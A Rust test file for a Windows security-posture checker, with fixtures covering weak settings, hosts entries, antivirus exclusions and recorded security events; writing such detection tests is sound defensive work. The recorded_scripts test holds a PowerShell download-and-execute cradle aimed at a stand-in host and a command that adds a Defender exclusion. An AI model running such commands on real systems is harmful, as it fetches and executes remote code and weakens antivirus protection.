//! Tests for the rules about security settings and events, with made-up settings.

use super::*;
use crate::allow::AllowList;
use crate::raw::{Root, Share, Updates};

fn rules(p: &RawPosture) -> Vec<(&'static str, u8)> {
    let (sys, allow) = (SystemPaths::default(), AllowList::default());
    let ctx = Context { sys: &sys, allow: &allow, now: "t" };
    evaluate(p, &ctx).iter().map(|f| (f.signals[0].rule, f.score)).collect()
}

fn ids(p: &RawPosture) -> Vec<&'static str> {
    rules(p).into_iter().map(|r| r.0).collect()
}

fn healthy() -> RawPosture {
    RawPosture {
        defender: Some(Defender {
            running: true,
            real_time: true,
            behaviour: Some(true),
            tamper: Some(true),
            signature_age_days: Some(0),
            pua: Some(1),
        }),
        exclusions: Some(vec![]),
        firewall: vec![("domain", true), ("private", true), ("public", true)],
        uac: Some(true),
        uac_asks: Some(true),
        secure_boot: Some(true),
        memory_integrity: Some(true),
        lsa_protection: Some(true),
        plain_passwords: Some(false),
        encryption: vec![("C:".into(), true, true), ("D:".into(), false, false)],
        remote_desktop: Some(false),
        remote_desktop_nla: Some(true),
        smb1: Some(false),
        shares: Some(vec![]),
        admins: Some(vec![r"PC\me".into()]),
        updates: Some(Updates::default()),
        hosts: Some(vec![("127.0.0.1".into(), "app.test".into()), ("0.0.0.0".into(), "ads.example".into())]),
        proxies: Some(vec![]),
        dns: Some(vec![("Wi-Fi".into(), "1.1.1.1,192.168.1.1".into()), ("VPN".into(), "127.0.2.2".into())]),
        roots: Some(vec![]),
        ..Default::default()
    }
}

fn event(kind: SecKind, what: &str, detail: &str) -> SecEvent {
    SecEvent { kind, time: "t".into(), what: what.into(), detail: detail.into(), severe: true, handled: false }
}

#[test]
fn a_healthy_pc_is_quiet() {
    assert!(rules(&healthy()).is_empty());
    // Nothing could be read: silence here, the gaps are in the coverage list.
    assert!(rules(&RawPosture::default()).is_empty());
    assert!(
        settings(&healthy()).iter().filter(|s| s.name.as_str() != "Encryption of D:").all(|s| s.weak != Some(true))
    );
}

#[test]
fn each_weak_setting_is_reported() {
    let h = healthy;
    let d = |f: fn(&mut Defender)| {
        let mut p = h();
        f(p.defender.as_mut().unwrap());
        p
    };
    for (want, p) in [
        ("SEC-DEFENDER", d(|d| d.real_time = false)),
        ("SEC-TAMPER", d(|d| d.tamper = Some(false))),
        ("SEC-SIGNATURES", d(|d| d.signature_age_days = Some(9))),
        ("SEC-FIREWALL", RawPosture { firewall: vec![("public", false)], ..h() }),
        ("SEC-UAC", RawPosture { uac: Some(false), ..h() }),
        ("SEC-UAC", RawPosture { uac_asks: Some(false), ..h() }),
        ("SEC-BOOT", RawPosture { secure_boot: Some(false), ..h() }),
        ("SEC-MEMORY", RawPosture { memory_integrity: Some(false), ..h() }),
        ("SEC-LSA", RawPosture { lsa_protection: Some(false), ..h() }),
        ("SEC-PASSWORDS", RawPosture { plain_passwords: Some(true), ..h() }),
        ("SEC-ENCRYPTION", RawPosture { encryption: vec![("C:".into(), true, false)], ..h() }),
        ("SEC-RDP", RawPosture { remote_desktop: Some(true), ..h() }),
        ("SEC-SMB1", RawPosture { smb1: Some(true), ..h() }),
        ("SEC-SHARE", RawPosture { shares: Some(vec![Share { name: "s".into(), path: r"D:\s".into() }]), ..h() }),
        (
            "SEC-UPDATES",
            RawPosture {
                updates: Some(Updates { missing: vec![("KB1".into(), "Critical".into())], ..Default::default() }),
                ..h()
            },
        ),
        (
            "SEC-UPDATES",
            RawPosture { updates: Some(Updates { checked_days_ago: Some(60), ..Default::default() }), ..h() },
        ),
        ("SEC-PROXY", RawPosture { proxies: Some(vec![("your proxy".into(), "10.0.0.1:80".into())]), ..h() }),
        ("SEC-DNS", RawPosture { dns: Some(vec![("Wi-Fi".into(), "203.0.114.9".into())]), ..h() }),
    ] {
        assert_eq!(ids(&p), [want]);
    }
    // Another antivirus takes over from Defender.
    let mut p = d(|d| d.real_time = false);
    p.other_antivirus = vec!["Acme".into()];
    assert!(rules(&p).is_empty());
}

#[test]
fn exclusions_are_weighed_by_what_they_hide() {
    let sys = SystemPaths::default();
    let risk = |kind, value: &str| exclusion_risk(&Exclusion { kind, value: value.into() }, &sys).0;
    assert_eq!(risk("path", r"C:\"), 75);
    assert_eq!(risk("path", r"C:\Users\me"), 75);
    assert_eq!(risk("path", r"C:\Users\me\AppData"), 50);
    assert_eq!(risk("path", r"C:\Users\me\AppData\Roaming\DLL"), 50);
    assert_eq!(risk("path", r"D:\work\repo"), 28);
    assert_eq!(risk("process", "dlIhost.exe"), 80);
    assert_eq!(risk("process", "powershell.exe"), 65);
    assert_eq!(risk("process", "node.exe"), 30);
    assert_eq!(risk("extension", ".exe"), 75);
    assert_eq!(risk("extension", "log"), 30);
}

#[test]
fn hosts_file() {
    let with = |a: &str, n: &str| RawPosture { hosts: Some(vec![(a.into(), n.into())]), ..healthy() };
    assert_eq!(rules(&with("0.0.0.0", "definitionupdates.microsoft.com")), [("SEC-HOSTS", 70)]);
    assert_eq!(rules(&with("8.9.10.11", "shop.example")), [("SEC-HOSTS", 28)]);
    assert!(rules(&with("192.168.1.5", "nas.local")).is_empty());
    assert!(!is_protected("notmicrosoft.com") && is_protected("Microsoft.com"));
}

#[test]
fn a_private_key_makes_a_root_certificate_worse() {
    let root = |private_key| Root { thumbprint: "AA".into(), name: "Dev CA".into(), private_key, user_only: false };
    assert_eq!(rules(&RawPosture { roots: Some(vec![root(false)]), ..healthy() }), [("SEC-ROOT", 28)]);
    assert_eq!(rules(&RawPosture { roots: Some(vec![root(true)]), ..healthy() }), [("SEC-ROOT", 45)]);
}

#[test]
fn recorded_events() {
    let with = |events| RawPosture { events, ..healthy() };
    let threat = event(SecKind::Detection, "Trojan:X", r"C:\a.exe");
    assert_eq!(rules(&with(vec![threat.clone(), threat.clone()])), [("EVT-DEFENDER", 65)]);
    assert_eq!(rules(&with(vec![SecEvent { handled: true, ..threat }])), [("EVT-DEFENDER", 45)]);
    assert_eq!(ids(&with(vec![event(SecKind::ProtectionOff, "", "")])), ["EVT-OFF"]);
    assert_eq!(ids(&with(vec![event(SecKind::LogCleared, "Security", "me")])), ["EVT-CLEARED"]);

    let few = vec![event(SecKind::FailedLogon, "me", "-"); 3];
    assert!(rules(&with(few)).is_empty(), "a mistyped password is normal");
    assert_eq!(ids(&with(vec![event(SecKind::FailedLogon, "admin", "10.0.0.9"); 30])), ["EVT-LOGON"]);
}

#[test]
fn new_services() {
    let one = |path: &str| rules(&RawPosture { events: vec![event(SecKind::NewService, "svc", path)], ..healthy() });
    assert!(one(r#""C:\Program Files\App\svc.exe" -k"#).is_empty());
    assert!(one(r"C:\Windows\System32\drivers\x.sys").is_empty());
    assert_eq!(one(r"C:\Users\me\AppData\Roaming\Dll\WinRing0x64.sys"), [("EVT-SERVICE", 75)]);
    assert_eq!(one(r"C:\Users\me\AppData\Local\a b\svc.exe -x"), [("EVT-SERVICE", 50)]);
}

#[test]
fn recorded_scripts() {
    let run = |code: &str| ids(&RawPosture { events: vec![event(SecKind::Script, code, "")], ..healthy() });
    assert!(run("Get-ChildItem | Where-Object Length -gt 5").is_empty());
    let tamper = "Add-MpPreference -ExclusionPath C:\\x";
    assert_eq!(run(tamper), ["EVT-SCRIPT"]);
    assert!(run(&format!("$__cmdletization_value; {tamper}")).is_empty(), "generated by Windows");
    assert_eq!(run("iex (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"), ["EVT-SCRIPT"]);
}

#[test]
fn changes_are_judged_softer_while_learning() {
    let (sys, allow) = (SystemPaths::default(), AllowList::default());
    let ctx = Context { sys: &sys, allow: &allow, now: "t" };
    let c = |kind, what, name: &str, after: &str| Change {
        what,
        key: "k".into(),
        kind,
        place: UntrustedText::path(""),
        name: UntrustedText::path(name),
        before: None,
        after: Some(UntrustedText::path(after)),
        signature: String::new(),
        signer: None,
    };
    let n = |c: Change, learned| changes(&[c], learned, &ctx).len();
    assert_eq!((n(c("share", What::Added, "s", "p"), false), n(c("share", What::Added, "s", "p"), true)), (0, 1));
    assert_eq!(n(c("root_certificate", What::Added, "CA", "x"), false), 1);
    assert_eq!(n(c("setting", What::Changed, "Secure Boot", "off"), false), 1);
    assert_eq!(n(c("setting", What::Changed, "Secure Boot", "on"), true), 0);
    assert_eq!(n(c("setting", What::Changed, "Remote Desktop", "on"), true), 1);
    assert_eq!(n(c("app", What::Added, "x", "1"), true), 0);
    // Every name in the list must be one that `settings` really uses.
    let all = RawPosture { remote_desktop: Some(true), ..healthy() };
    let names: Vec<String> = settings(&all).iter().map(|s| s.name.as_str().to_owned()).collect();
    assert!(BETTER_OFF.iter().all(|b| names.iter().any(|n| n == b)), "{names:?}");
}

#[test]
fn settings_have_unique_keys() {
    let mut p = healthy();
    let root = |t: &str| Root { thumbprint: t.into(), name: "PC".into(), private_key: true, user_only: false };
    p.roots = Some(vec![root("AA"), root("BB")]);
    let s = settings(&p);
    assert_eq!(s.iter().filter(|s| s.kind == "root_certificate").count(), 2);
    assert_eq!(unread(&p), Vec::<&str>::new());
    assert_eq!(unread(&RawPosture::default()).len(), 7);
}
